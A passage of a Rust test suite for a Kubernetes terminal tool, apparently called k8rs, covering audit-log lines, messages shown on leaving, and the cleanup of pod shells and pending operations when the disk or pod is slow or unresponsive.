            apply_msg(&mut app, &session, t);
            app.op_requests.clear();
            assert!(app.confirm.is_some());
            assert_eq!(leave(&mut app, &session), None);
            assert_eq!(finish_op(&session, limit), None);
            let text = std::fs::read_to_string(&path).unwrap_or_default();
            assert!(text.ends_with("\tcancelled\n"), "{name}: {text:?}");
            std::fs::remove_file(&path).unwrap();
            std::fs::remove_dir(&dir).unwrap();
        }
    }

    #[test]
    fn every_cancel_on_a_slow_disk_has_its_line_when_k8rs_is_left() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let dir = std::env::temp_dir().join(format!("k8rs-slow-{}", std::process::id()));
        let path = dir.join("audit.log");
        let log = audit::AuditLog::new(Some(path.clone()));
        *log.stalls.lock().unwrap() = [500, 100, 100].map(Duration::from_millis).into();
        give_ops_with(&mut app, log);
        for id in 1..=3 {
            begin_op(&app, &session, restart_web(id, Step::Check));
            // The first one could not read the object and is writing that line by now.
            thread::sleep(Duration::from_millis(100));
            begin_op(&app, &session, restart_web(id, Step::Cancel));
        }
        assert_eq!(leave_ops(&mut app, &session, OP_EXIT_LIMIT), None);
        drop(session);
        let text = std::fs::read_to_string(&path).unwrap_or_default();
        assert_eq!(text.matches("\tcancelled\n").count(), 3, "{text:?}");
        std::fs::remove_file(&path).unwrap();
        std::fs::remove_dir(&dir).unwrap();
    }

    // The line is still written once the disk is back, so a test can remove its file.
    fn wait_for_line(path: &Path, says: &str) {
        let end = Instant::now() + Duration::from_secs(10);
        while !std::fs::read_to_string(path).is_ok_and(|text| text.contains(says)) {
            assert!(Instant::now() < end, "no line {says:?}");
            thread::sleep(Duration::from_millis(20));
        }
    }

    const HANGS: Duration = Duration::from_secs(3);
    const AT_ONCE: Duration = Duration::from_millis(1500);
    const LEFT_WITHOUT_A_LINE: &str = "a sh may be left in the container c of lab/web-1\n\
        the audit log may have no line for the end of a shell";

    fn running_shell(session: &Session) {
        running(session, Step::Send, async { None });
        session.op_tasks.borrow_mut()[0].asked.0 = shell_op();
    }

    #[test]
    fn leaving_does_not_wait_for_a_disk_that_hangs_on_a_cancel() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let dir = std::env::temp_dir().join(format!("k8rs-hangs-{}", std::process::id()));
        let path = dir.join("audit.log");
        let log = audit::AuditLog::new(Some(path.clone()));
        *log.stalls.lock().unwrap() = [HANGS].into();
        give_ops_with(&mut app, log);
        begin_op(&app, &session, restart_web(1, Step::Cancel));
        let start = Instant::now();
        let told = leave_ops(&mut app, &session, Duration::from_millis(50));
        end_session(session, Duration::from_millis(50));
        let took = start.elapsed();
        let says = "the audit log may have no line for the cancel";
        assert_eq!(told.as_deref(), Some(says));
        assert!(took < AT_ONCE, "leaving took {took:?}");
        wait_for_line(&path, "\tcancelled\n");
        std::fs::remove_file(&path).unwrap();
        std::fs::remove_dir(&dir).unwrap();
    }

    #[test]
    fn leaving_does_not_wait_for_a_disk_that_hangs_on_the_end_of_a_shell() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let t = open_on_slow_disk("shell-hangs", HANGS);
        lock(&session.shells).push((1, t.shell));
        let start = Instant::now();
        let told = leave_ops(&mut app, &session, Duration::from_millis(500));
        end_session(session, Duration::from_millis(50));
        let took = start.elapsed();
        assert!(took < AT_ONCE, "leaving took {took:?}");
        let says = LEFT_WITHOUT_A_LINE;
        assert_eq!(told.as_deref(), Some(says));
        wait_for_line(&t.log, "\tThe shell did not open.\n");
        clean(&t.log);
    }

    // Neither the pod nor the disk reacts, whether the shell had the terminal or never got it.
    #[test]
    fn a_shell_that_does_not_end_is_said_to_stay_in_its_container_also_when_the_disk_hangs() {
        for ran in [false, true] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            let t = open_deaf_on_slow_disk(&format!("deaf-hangs-{ran}"), HANGS);
            if ran {
                running_shell(&session);
                begin_end(&session, (1, shell_op()), async {
                    t.shell.give_up(&End::Stopped).await
                });
            } else {
                lock(&session.shells).push((1, t.shell));
            }
            // Longer than the pod has to react to Ctrl+D.
            let told = leave_ops(&mut app, &session, Duration::from_millis(1300));
            assert_eq!(told.as_deref(), Some(LEFT_WITHOUT_A_LINE), "ran: {ran}");
            assert_eq!(end_session(session, Duration::from_millis(50)), None);
            wait_for_line(&t.log, "\tA sh may be left in the container c. The shell ");
            clean(&t.log);
        }
    }

    // Its pod does not react to Ctrl+D, and the audit log takes its line or not.
    #[test]
    fn a_shell_that_does_not_end_when_leaving_is_said_to_stay_in_its_container() {
        let limit = Duration::from_secs(5);
        let says = "a sh may be left in the container c of lab/web-1";
        let new_app = || App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        for refused in [false, true] {
            let session = session();
            let t = open_deaf(&format!("deaf-waits-{refused}"));
            if refused {
                refuse_lines(&t.log);
            }
            lock(&session.shells).push((1, t.shell));
            let told = leave_ops(&mut new_app(), &session, limit).unwrap_or_default();
            let lines: Vec<_> = told.lines().collect();
            assert_eq!(lines.first(), Some(&says), "{told}");
            assert_eq!(lines.len(), if refused { 2 } else { 1 }, "{told}");
            assert_eq!(end_session(session, limit), None);
            remove_log(&t.log, refused);
        }

        let session = session();
        let t = open_deaf("deaf-too-late");
        lock(&session.shells).push((1, t.shell));
        assert_eq!(end_session(session, limit).as_deref(), Some(says));
        clean(&t.log);
    }

    // k8rs got SIGTERM while the shell had the terminal: its end is read, but no longer drawn.
    #[test]
    fn a_shell_that_does_not_end_at_a_signal_is_said_to_stay_in_its_container() {
        let (tx, rx) = mpsc::channel();
        let session = Session { tx, ..session() };
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let t = open_deaf("deaf-signal");
        running_shell(&session);
        let mut shell = t.shell;
        let (_hand, keys) = keys();
        let (_halt, stop) = watch::channel(true);
        begin_end(&session, (1, shell_op()), async move {
            let end = shell.run(keys, tokio::io::sink(), stop).await;
            shell.end(&end)
        });
        let over = rx.recv_timeout(Duration::from_secs(5)).unwrap();
        apply_msg(&mut app, &session, over);
        let told = leave_ops(&mut app, &session, Duration::from_secs(5));
        let says = "a sh may be left in the container c of lab/web-1";
        assert_eq!(told.as_deref(), Some(says));
        clean(&t.log);
    }

    // It connected when `leave_ops` had looked for it already.
    #[test]
    fn a_shell_that_connects_too_late_has_its_line_but_a_disk_that_hangs_is_not_waited_for() {
        for (name, stall) in [
            ("shell-late", Duration::from_millis(400)),
            ("shell-late-hangs", HANGS),
        ] {
            let session = session();
            let t = open_on_slow_disk(name, stall);
            lock(&session.shells).push((1, t.shell));
            let start = Instant::now();
            let told = end_session(session, Duration::from_secs(1));
            let took = start.elapsed();
            assert!(took < AT_ONCE, "{name}: leaving took {took:?}");
            let says = LEFT_WITHOUT_A_LINE;
            assert_eq!(told.as_deref(), (stall == HANGS).then_some(says), "{name}");
            if stall < HANGS {
                assert_eq!(outcomes(&t.log), ["sending", "The shell did not open."]);
            }
            wait_for_line(&t.log, "\tThe shell did not open.\n");
            clean(&t.log);
        }
    }

    fn connect_slowly(session: &Session, app: &mut App, log: &Path) -> mpsc::Receiver<Vec<u8>> {
        let (url, typed) = pod(FakePod::Slow);
        let audit = audit::AuditLog::new(Some(log.to_owned()));
        give_ops_at(app, &session.runtime, &url, audit);
        let (id, op, step) = (1, shell_op(), Step::Send);
        begin_op(app, session, OpRequest { id, op, step });
        // Not known yet: it may still connect, and is ended then.
        assert_eq!(leave_ops(app, session, Duration::from_millis(50)), None);
        typed
    }

    const NO_ANSWER_OF_SHELL: &str = "no answer yet about the shell of lab/web-1. \
        A sh may be left in the container c: it runs no command and ends with the container";

    #[test]
    fn a_write_without_an_answer_is_named_and_the_container_of_a_shell_is_cleaned() {
        let says = "no answer yet about the restart of lab/web. \
            It may have been done; check it before you try again";
        assert_eq!(no_answer_yet(&restart_web(1, Step::Send).op), says);
        let mut op = shell_op();
        if let Op::Exec { container, .. } = &mut op {
            *container = "c\u{1b}\n".into();
        }
        let text = no_answer_yet(&op);
        assert!(text.contains(" in the container c"), "{text}");
        assert!(!text.contains(char::is_control), "{text:?}");
    }

    fn run_tick() -> Op {
        Op::RunNow {
            namespace: "lab".into(),
            name: "tick".into(),
            uid: "u".into(),
            run: Some(Box::new(cronjob::JobRun {
                name: "tick-manual-101503".into(),
                generation: Some(3),
                warnings: vec![],
            })),
        }
    }

    const NOT_LOGGED: &str = "Done.\nThe audit log has no line for this result: disk full";
    const RUN_IS_DONE: &str = "the manual run of lab/tick: Created the Job lab/tick-manual-101503.";

    #[test]
    fn a_manual_run_without_an_answer_on_leaving_names_its_job() {
        let session = session();
        running(&session, Step::Send, std::future::pending());
        session.op_tasks.borrow_mut()[0].asked.0 = run_tick();
        let told = finish_op(&session, Duration::from_millis(50));
        let says = "no answer yet about the manual run of lab/tick. The Job \
            lab/tick-manual-101503 may have been created; look for it before you try again";
        assert_eq!(told.as_deref(), Some(says));
    }

    #[test]
    fn a_manual_run_that_is_answered_on_leaving_names_its_job() {
        let logged = |more: &str| format!("{RUN_IS_DONE}{more}");
        for (message, says) in [
            ("Done.", logged("")),
            (
                NOT_LOGGED,
                logged(" The audit log has no line for this result: disk full"),
            ),
        ] {
            let session = session();
            let (tx, _rx) = mpsc::channel();
            running(&session, Step::Send, async move {
                tell_op(&tx, 1, answer(true, message), &run_tick())
            });
            let told = finish_op(&session, Duration::from_secs(5));
            assert_eq!(told, Some(says));
        }
        let refused = unseen(&answer(false, "Not done.\nquota"), &run_tick());
        let says = "the manual run of lab/tick: Not done. quota";
        assert_eq!(refused.as_deref(), Some(says));
    }

    #[test]
    fn a_manual_run_whose_context_was_left_names_its_job() {
        for (message, mark, more) in [
            ("Done.", Mark::Ok, ""),
            (
                NOT_LOGGED,
                Mark::Warn,
                " The audit log has no line for this result: disk full",
            ),
        ] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            app.confirm_ids = 1;
            running(&session, Step::Send, std::future::pending());
            session.op_tasks.borrow_mut()[0].asked.0 = run_tick();
            leave_context(&mut app, &session, "other");
            let done = Msg::Op(1, Box::new(answer(true, message)));
            apply_msg(&mut app, &session, done);
            let status = app.status.as_ref().map(|s| (s.mark, s.text.clone()));
            let says = format!("In dev: {RUN_IS_DONE}{more}");
            assert_eq!(status, Some((Some(mark), says)));
        }
    }

    // One row cuts off the end of so long a text: the name of the Job, or that a line is missing.
    #[test]
    fn a_manual_run_whose_context_was_left_is_said_whole_on_leaving_k8rs() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.confirm_ids = 1;
        let (tx, rx) = mpsc::channel();
        running(&session, Step::Send, async move {
            tell_op(&tx, 1, answer(true, NOT_LOGGED), &run_tick())
        });
        session.op_tasks.borrow_mut()[0].asked.0 = run_tick();
        leave_context(&mut app, &session, "other");
        let done = rx.recv_timeout(Duration::from_secs(5)).unwrap();
        apply_msg(&mut app, &session, done);
        assert!(app.status.is_some());
        forget_shown_op(&session);
        leave_context(&mut app, &session, "third");
        assert_eq!(told(&app), None, "it was on the screen");
        forget_shown_op(&session);
        let told = leave_ops(&mut app, &session, Duration::from_secs(5));
        let lost = "The audit log has no line for this result: disk full";
        assert_eq!(told, Some(format!("In dev: {RUN_IS_DONE} {lost}")));
    }

    // Another cluster may have a CronJob of the same name.
    #[test]
    fn a_manual_run_without_an_answer_names_the_context_that_was_left() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.confirm_ids = 1;
        running(&session, Step::Send, std::future::pending());
        session.op_tasks.borrow_mut()[0].asked.0 = run_tick();
        leave_context(&mut app, &session, "other");
        let told = leave_ops(&mut app, &session, Duration::from_millis(50));
        let says = "In dev: no answer yet about the manual run of lab/tick. The Job \
            lab/tick-manual-101503 may have been created; look for it before you try again";
        assert_eq!(told.as_deref(), Some(says));
    }

    // Another cluster may have a workload of the same name.
    #[test]
    fn what_is_said_on_leaving_names_the_context_of_a_write_only_when_it_was_left() {
        type Run = std::pin::Pin<Box<dyn Future<Output = Option<String>> + Send>>;
        type Case = (Step, fn() -> Run, &'static str);
        let cases: [Case; 5] = [
            (
                Step::Send,
                || Box::pin(async { Some("the restart of lab/web: Done.".into()) }),
                "the restart of lab/web: Done.",
            ),
            (
                Step::Send,
                || Box::pin(std::future::pending()),
                "no answer yet about the restart of lab/web. \
                 It may have been done; check it before you try again",
            ),
            (
                Step::Refuse,
                || Box::pin(std::future::pending()),
                "the audit log may have no line for the refused restart of lab/web",
            ),
            (
                Step::Cancel,
                || Box::pin(async { Some("disk full".into()) }),
                "the audit log has no line for the cancel: disk full",
            ),
            (
                Step::Cancel,
                || Box::pin(std::future::pending()),
                "the audit log may have no line for the cancel",
            ),
        ];
        for (step, run, says) in cases {
            for (left, place) in [(0, ""), (1, "In dev: ")] {
                let session = session();
                running(&session, step, run());
                session.left_dialog.store(left, Ordering::SeqCst);
                let told = finish_op(&session, Duration::from_millis(50));
                assert_eq!(told, Some(format!("{place}{says}")));
            }
        }
    }

    #[test]
    fn cancels_without_a_line_are_counted_for_each_context_that_was_left() {
        let session = session();
        for (id, context) in [
            (1, "dev"),
            (2, "dev"),
            (3, "prod"),
            (4, "open"),
            (5, "open"),
        ] {
            running(&session, Step::Cancel, async { Some("disk full".into()) });
            let mut tasks = session.op_tasks.borrow_mut();
            let task = tasks.last_mut().unwrap();
            (task.id, task.asked.1) = (id, context.into());
        }
        session.left_dialog.store(3, Ordering::SeqCst);
        let told = finish_op(&session, Duration::from_secs(5));
        let says = "In dev: the audit log has no line for 2 cancels: disk full\n\
            In prod: the audit log has no line for the cancel: disk full\n\
            the audit log has no line for 2 cancels: disk full";
        assert_eq!(told.as_deref(), Some(says));
    }

    // The status line cuts them to one row, where these two look the same.
    #[test]
    fn long_context_names_that_differ_at_the_start_are_told_apart_on_leaving() {
        let session = session();
        let names = ["eu-west-1", "us-east-1\u{1b}\n"]
            .map(|region| format!("arn:aws:eks:{region}:123456789012:cluster/prod"));
        for name in names {
            running(&session, Step::Cancel, async { Some("disk full".into()) });
            session.op_tasks.borrow_mut().last_mut().unwrap().asked.1 = name.into();
        }
        session.left_dialog.store(1, Ordering::SeqCst);
        let told = finish_op(&session, Duration::from_secs(5));
        let line = |region| {
            format!(
                "In arn:aws:eks:{region}:123456789012:cluster/prod: \
                 the audit log has no line for the cancel: disk full"
            )
        };
        let says = format!("{}\n{}", line("eu-west-1"), line("us-east-1"));
        assert_eq!(told, Some(says));
    }

    // The answer comes before k8rs ends, or not at all.
    #[test]
    fn a_shell_without_an_answer_names_the_context_that_was_left() {
        let refused = "the shell of lab/web-1: Not done. no node";
        for (wait, says) in [(200, refused), (60_000, NO_ANSWER_OF_SHELL)] {
            let session = session();
            running(&session, Step::Send, async move {
                tokio::time::sleep(Duration::from_millis(wait)).await;
                Some(refused.to_owned())
            });
            session.op_tasks.borrow_mut()[0].asked.0 = shell_op();
            session.left_dialog.store(1, Ordering::SeqCst);
            assert_eq!(finish_op(&session, Duration::from_millis(50)), None);
            thread::sleep(Duration::from_millis(400));
            let told = end_session(session, Duration::from_secs(5));
            assert_eq!(told, Some(format!("In dev: {says}")));
        }
    }

    #[test]
    fn a_shell_that_may_be_left_names_the_context_that_was_left() {
        let left = "a sh may be left in the container c of lab/web-1";
        let limit = Duration::from_secs(5);

        // Its end was begun, and is not over in time.
        let session_of_end = session();
        running_shell(&session_of_end);
        begin_end(&session_of_end, (1, shell_op()), std::future::pending());
        session_of_end.left_dialog.store(1, Ordering::SeqCst);
        let told = finish_op(&session_of_end, Duration::from_millis(50));
        let says = format!("In dev: {left}\nIn dev: {NO_SHELL_LINE}");
        assert_eq!(told, Some(says));

        // It connected after the last look, so only the shell itself knows its context.
        let session = session();
        let t = open_deaf("deaf-left-context");
        lock(&session.shells).push((1, t.shell));
        session.left_dialog.store(1, Ordering::SeqCst);
        let told = end_session(session, limit);
        assert_eq!(told, Some(format!("In kind: {left}")));
        clean(&t.log);
    }

    #[test]
    fn a_shown_cancel_of_a_manual_run_that_was_left_is_not_said_again() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.confirm_ids = 1;
        running(&session, Step::Cancel, async { Some("disk full".into()) });
        session.op_tasks.borrow_mut()[0].asked.0 = run_tick();
        leave_context(&mut app, &session, "other");
        let lost = OpAnswer::Cancelled(Err("disk full".into()));
        apply_msg(&mut app, &session, Msg::Op(1, Box::new(lost)));
        assert!(app.status.is_some());
        forget_shown_op(&session);
        let told = leave_ops(&mut app, &session, Duration::from_secs(5));
        assert_eq!(told, None);
    }

    #[test]
    fn a_shell_without_an_answer_on_leaving_is_said_to_stay_in_its_container() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let (url, _typed) = pod(FakePod::Slow);
        let log = scratch("shell-no-answer");
        let audit = audit::AuditLog::new(Some(log.clone()));
        give_ops_at(&mut app, &session.runtime, &url, audit);
        let (id, op, step) = (1, shell_op(), Step::Send);
        begin_op(&app, &session, OpRequest { id, op, step });
        let told = leave_ops(&mut app, &session, Duration::from_millis(50));
        assert_eq!(told, None);
        let told = end_session(session, Duration::from_secs(5));
        assert_eq!(told.as_deref(), Some(NO_ANSWER_OF_SHELL));
        assert_eq!(outcomes(&log), ["sending"]);
        clean(&log);
    }

    // It is known by the time k8rs ends that nothing was started.
    #[test]
    fn the_answer_of_a_shell_that_comes_while_leaving_is_said_in_place_of_no_answer() {
        let session = session();
        let said = async {
            tokio::time::sleep(Duration::from_millis(200)).await;
            Some("the shell of lab/web-1: Not done. no node".to_owned())
        };
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        running(&session, Step::Send, said);
        session.op_tasks.borrow_mut()[0].asked.0 = shell_op();
        let limit = Duration::from_millis(50);
        assert_eq!(leave_ops(&mut app, &session, limit), None);
        thread::sleep(Duration::from_millis(400));
        let told = end_session(session, Duration::from_secs(5));
        let says = "the shell of lab/web-1: Not done. no node";
        assert_eq!(told.as_deref(), Some(says));
    }

    // While a mark is saved, for example.
    #[test]
    fn a_shell_that_connects_when_leaving_has_looked_is_ended_in_the_pod_too() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let log = scratch("shell-after-look");
        let typed = connect_slowly(&session, &mut app, &log);
        let by = Instant::now() + Duration::from_secs(5);
        while lock(&session.shells).is_empty() {
            assert!(Instant::now() < by, "it did not connect");
            thread::sleep(Duration::from_millis(10));
        }
        let start = Instant::now();
        assert_eq!(end_session(session, Duration::from_secs(5)), None);
        let took = start.elapsed();
        assert_eq!(outcomes(&log), ["sending", "The shell did not open."]);
        let keys: Vec<u8> = typed.try_iter().flatten().collect();
        assert_eq!(keys, [21, 4], "the shell stays in the container");
        assert!(took < AT_ONCE, "leaving took {took:?}");
        clean(&log);
    }

    // The first one takes longer to end than the second one to connect.
    #[test]
    fn no_shell_connects_while_the_last_ones_are_ended() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let log = scratch("shell-after-last-look");
        let typed = connect_slowly(&session, &mut app, &log);
        let t = open_on_slow_disk("shell-last-look", 2 * CONNECTS);
        lock(&session.shells).push((2, t.shell));
        let told = end_session(session, Duration::from_secs(5));
        assert_eq!(told.as_deref(), Some(NO_ANSWER_OF_SHELL));
        assert_eq!(outcomes(&t.log), ["sending", "The shell did not open."]);
        assert_eq!(outcomes(&log), ["sending"], "it connected");
        assert_eq!(typed.try_iter().count(), 0);
        clean(&t.log);
        clean(&log);
    }

    // After `LoginGone` a second one may be asked for while the first still connects.
    #[test]
    fn a_second_shell_that_connects_does_not_take_the_place_of_one_that_waits() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let (url, typed) = pod(FakePod::EndsAtCtrlD);
        let log = scratch("shell-second");
        for id in [1, 2] {
            leave_context(&mut app, &session, "dev");
            let audit = audit::AuditLog::new(Some(log.clone()));
            give_ops_at(&mut app, &session.runtime, &url, audit);
            let (op, step) = (shell_op(), Step::Send);
            begin_op(&app, &session, OpRequest { id, op, step });
        }
        assert_eq!(leave_ops(&mut app, &session, Duration::from_secs(5)), None);
        let closed = "The shell did not open.";
        assert_eq!(outcomes(&log), ["sending", "sending", closed, closed]);
        let ended = typed.try_iter().filter(|keys| keys.contains(&4)).count();
        assert_eq!(ended, 2, "a shell stays in the container");
        clean(&log);
    }

    // The message of the second one was read while the first had the terminal.
    #[test]
    fn shells_that_wait_open_one_after_the_other_without_a_key() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        assert_eq!(wake_for(&app, &session), None);
        let tries = ["shell-turn-1", "shell-turn-2"].map(|n| open_on_slow_disk(n, Duration::ZERO));
        let mut logs = Vec::new();
        for (id, t) in (1..).zip(tries) {
            lock(&session.shells).push((id, t.shell));
            logs.push(t.log);
        }
        for id in [1, 2] {
            assert_eq!(wake_for(&app, &session), Some(Duration::ZERO));
            app.quit = true;
            assert!(next_shell(&app, &session).is_none(), "k8rs has to go");
            app.quit = false;
            assert_eq!(next_shell(&app, &session).map(|(id, _)| id), Some(id));
        }
        assert_eq!(wake_for(&app, &session), None);
        assert!(next_shell(&app, &session).is_none());
        logs.iter().for_each(|log| clean(log));
    }

    // Only a new login leaves the context while a shell connects: the dialog takes every key. After
    // it `x` goes on to another context.
    #[test]
    fn a_shell_that_was_asked_for_before_the_context_was_left_does_not_open() {
        for (name, to) in [("shell-other", Some("other")), ("shell-login", None)] {
            let (tx, rx) = mpsc::channel();
            let session = Session { tx, ..session() };
            *session.target.borrow_mut() = "dev".into();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            let (url, typed) = pod(FakePod::Slow);
            let log = scratch(name);
            let audit = audit::AuditLog::new(Some(log.clone()));
            give_ops_at(&mut app, &session.runtime, &url, audit);
            app.confirm_ids = 1;
            let (id, op, step) = (1, shell_op(), Step::Send);
            begin_op(&app, &session, OpRequest { id, op, step });
            apply_msg(&mut app, &session, Msg::LoginGone(0));
            let again = app.switch_request.take().unwrap();
            assert_eq!(again, "dev".into());
            for context in std::iter::once(again.name.as_str()).chain(to) {
                leave_context(&mut app, &session, context);
            }
            let connected = rx.recv_timeout(Duration::from_secs(5)).unwrap();
            assert!(matches!(connected, Msg::Shell), "{name}");
            let next = next_shell(&app, &session).map(|(id, _)| id);
            assert_eq!(next, None, "{name}: it takes the terminal");
            settle(&mut app, &session, false);
            assert_eq!(wake_for(&app, &session), None, "{name}");
            let over = rx.recv_timeout(Duration::from_secs(5)).unwrap();
            apply_msg(&mut app, &session, over);
            let says = "The shell in lab/web-1 did not open: its connection was left meanwhile.";
            let status = app.status.as_ref().unwrap();
            assert_eq!(
                (status.mark, status.text.as_str()),
                (Some(Mark::Warn), says)
            );
            assert_eq!(outcomes(&log), ["sending", says], "{name}");
            let keys: Vec<u8> = typed.try_iter().flatten().collect();
            assert_eq!(keys, [21, 4], "{name}: the shell stays in the container");
            assert!(session.op_tasks.borrow().is_empty(), "{name}");
            clean(&log);
        }
    }

    #[test]
    fn a_shell_of_the_new_connection_opens_although_one_of_the_old_waits_before_it() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.confirm_ids = 1;
        leave_context(&mut app, &session, "dev");
        let tries = ["shell-old", "shell-new"].map(|n| open_on_slow_disk(n, Duration::ZERO));
        let mut logs = Vec::new();
        for (id, t) in (1..).zip(tries) {
            lock(&session.shells).push((id, t.shell));
            // Its connection lives as long as its runtime.
            logs.push((t.log, t.runtime));
        }
        assert_eq!(next_shell(&app, &session).map(|(id, _)| id), Some(2));
        assert!(next_shell(&app, &session).is_none());
        assert_eq!(leave_ops(&mut app, &session, Duration::from_secs(5)), None);
        logs.iter().for_each(|(log, _)| clean(log));
    }

    #[test]
    fn a_shell_keeps_the_terminal_when_the_end_of_the_one_before_it_comes_late() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let (tx, rx) = mpsc::channel();
        let over = |id| Msg::ShellOver(id, Mark::Ok, format!("{id} ended"), false);
        let (halt, _stop) = watch::channel(false);
        let late = thread::spawn(move || {
            thread::sleep(Duration::from_millis(100));
            tx.send(over(2)).unwrap();
        });
        run_unseen(&mut app, &session, (&rx, vec![over(1)]), &halt, |msg| {
            is_end_of(msg, 2)
        });
        assert_eq!(app.status.unwrap().text, "1 ended. 2 ended");
        late.join().unwrap();
    }

    #[test]
    fn every_shell_that_never_opened_and_has_no_line_is_told_on_leaving() {
        type Leave = fn(Session) -> Option<String>;
        let before: Leave = |session| {
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            leave_ops(&mut app, &session, Duration::from_secs(5))
        };
        let too_late: Leave = |session| end_session(session, Duration::from_secs(5));
        for (name, leave) in [("both-before", before), ("both-too-late", too_late)] {
            let session = session();
            let tries = [1, 2].map(|id| open_on_slow_disk(&format!("{name}-{id}"), Duration::ZERO));
            let mut logs = Vec::new();
            for (id, t) in (1..).zip(tries) {
                refuse_lines(&t.log);
                lock(&session.shells).push((id, t.shell));
                logs.push((t.log, t.runtime));
            }
            let told = leave(session).unwrap_or_default();
            let says = "the audit log has no line for the end of a shell: could not open ";
            assert_eq!(told.lines().count(), 2, "{name}: {told}");
            assert!(told.lines().all(|line| line.starts_with(says)), "{told}");
            logs.iter().for_each(|(log, _)| remove_log(log, true));
        }
    }

    // Nothing can be written to a directory, so the lines after `sending` are refused.
    fn refuse_lines(log: &Path) {
        std::fs::remove_file(log).unwrap();
        std::fs::create_dir(log).unwrap();
    }

    // Whether the reason is there, once and alone, exactly when the line was refused.
    fn assert_told_once(told: Option<&str>, refused: bool, name: &str) {
        let says = "the audit log has no line for the end of a shell: could not open ";
        let named = told.is_some_and(|text| text.starts_with(says) && text.lines().count() == 1);
        assert_eq!(named, refused, "{name}: {told:?}");
        assert_eq!(told.is_some(), refused, "{name}: {told:?}");
    }

    fn remove_log(log: &Path, refused: bool) {
        if refused {
            std::fs::remove_dir(log).unwrap();
            std::fs::remove_dir(log.parent().unwrap()).unwrap();
        } else {
            clean(log);
        }
    }

    #[test]
    fn a_shell_that_never_opened_and_has_no_line_is_told_on_leaving() {
        type Leave = fn(Session) -> Option<String>;
        let limit = Duration::from_secs(5);
        let before: Leave = |session| {
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            let told = leave_ops(&mut app, &session, Duration::from_secs(5));
            assert_eq!(end_session(session, Duration::from_secs(5)), None);
            told
        };
        let too_late: Leave = |session| end_session(session, Duration::from_secs(5));
        for (name, leave) in [("before", before), ("too-late", too_late)] {
            for refused in [true, false] {
                let session = session();
                let t = open_on_slow_disk(&format!("lost-{name}-{refused}"), Duration::ZERO);
                if refused {
                    refuse_lines(&t.log);
                }
                lock(&session.shells).push((1, t.shell));
                let start = Instant::now();
                let told = leave(session);
                assert!(start.elapsed() < limit, "{name}");
                assert_told_once(told.as_deref(), refused, name);
                remove_log(&t.log, refused);
            }
        }
    }

    // Runs a test again in a terminal it may not set: in the background, with nobody in its session
    // who could bring it to the front.
    fn assert_passes_in_the_background(test: &str) {
        const RUN: &str = r#"
            sh -c 'set -m; {
                until [ -e "$DIR/go" ]; do sleep 0.05; done
                "$EXE" --exact "$TEST" --nocapture
                echo $? > "$DIR/code.new"; mv "$DIR/code.new" "$DIR/code"
            } < /dev/null > "$DIR/out" 2>&1 &'
            : > "$DIR/go"
            for i in $(seq 400); do [ -e "$DIR/code" ] && break; sleep 0.05; done
            cat "$DIR/out"; exit "$(cat "$DIR/code")""#;
        let dir = std::env::temp_dir().join(format!("k8rs-background-{}", std::process::id()));
        std::fs::create_dir(&dir).unwrap();
        let ran = std::process::Command::new("script")
            .args(["-qfec", RUN, "/dev/null"])
            .env("DIR", &dir)
            .env("EXE", std::env::current_exe().unwrap())
            .env("TEST", test)
            .env("SHELL", "/bin/sh")
            .env(IN_BACKGROUND, "1")
            .stdin(std::process::Stdio::null())
            .output()
            .unwrap();
        for file in ["go", "out", "code"] {
            let _ = std::fs::remove_file(dir.join(file));
        }
        std::fs::remove_dir(&dir).unwrap();
        let said = String::from_utf8_lossy(&ran.stdout);
        assert!(ran.status.success(), "{said}");
        assert!(said.contains("1 passed"), "{said}");
    }

    const IN_BACKGROUND: &str = "K8RS_TEST_IN_BACKGROUND";

    #[test]
    fn a_shell_that_cannot_get_the_terminal_back_is_ended_on_leaving() {
        if std::env::var_os(IN_BACKGROUND).is_none() {
            let test = "tests::a_shell_that_cannot_get_the_terminal_back_is_ended_on_leaving";
            return assert_passes_in_the_background(test);
        }
        // So the shell gets its keys, and then neither it nor k8rs the terminal.
        assert!(tty::keys().is_ok());
        assert!(enable_raw_mode().is_err());
        for refused in [true, false] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            let t = open_on_slow_disk(&format!("no-terminal-{refused}"), Duration::ZERO);
            if refused {
                refuse_lines(&t.log);
            }
            lock(&session.shells).push((1, t.shell));
            let screen = CrosstermBackend::new(std::io::stdout());
            let mut terminal = ratatui::Terminal::new(screen).unwrap();
            // One that has stopped: its end of the channel is gone.
            let mut reader = TerminalReader {
                tx: mpsc::channel().0,
                state: Arc::new(AtomicU8::new(STOPPED)),
                over: mpsc::channel().1,
            };
            let (_tx, rx) = mpsc::channel();
            let gave = give_shell(&mut terminal, &mut reader, &mut app, &session, &rx);
            std::mem::forget(terminal);
            assert!(gave.is_err());
            assert!(!lock(&session.shells).is_empty(), "the shell is lost");
            let told = leave_ops(&mut app, &session, Duration::from_secs(5));
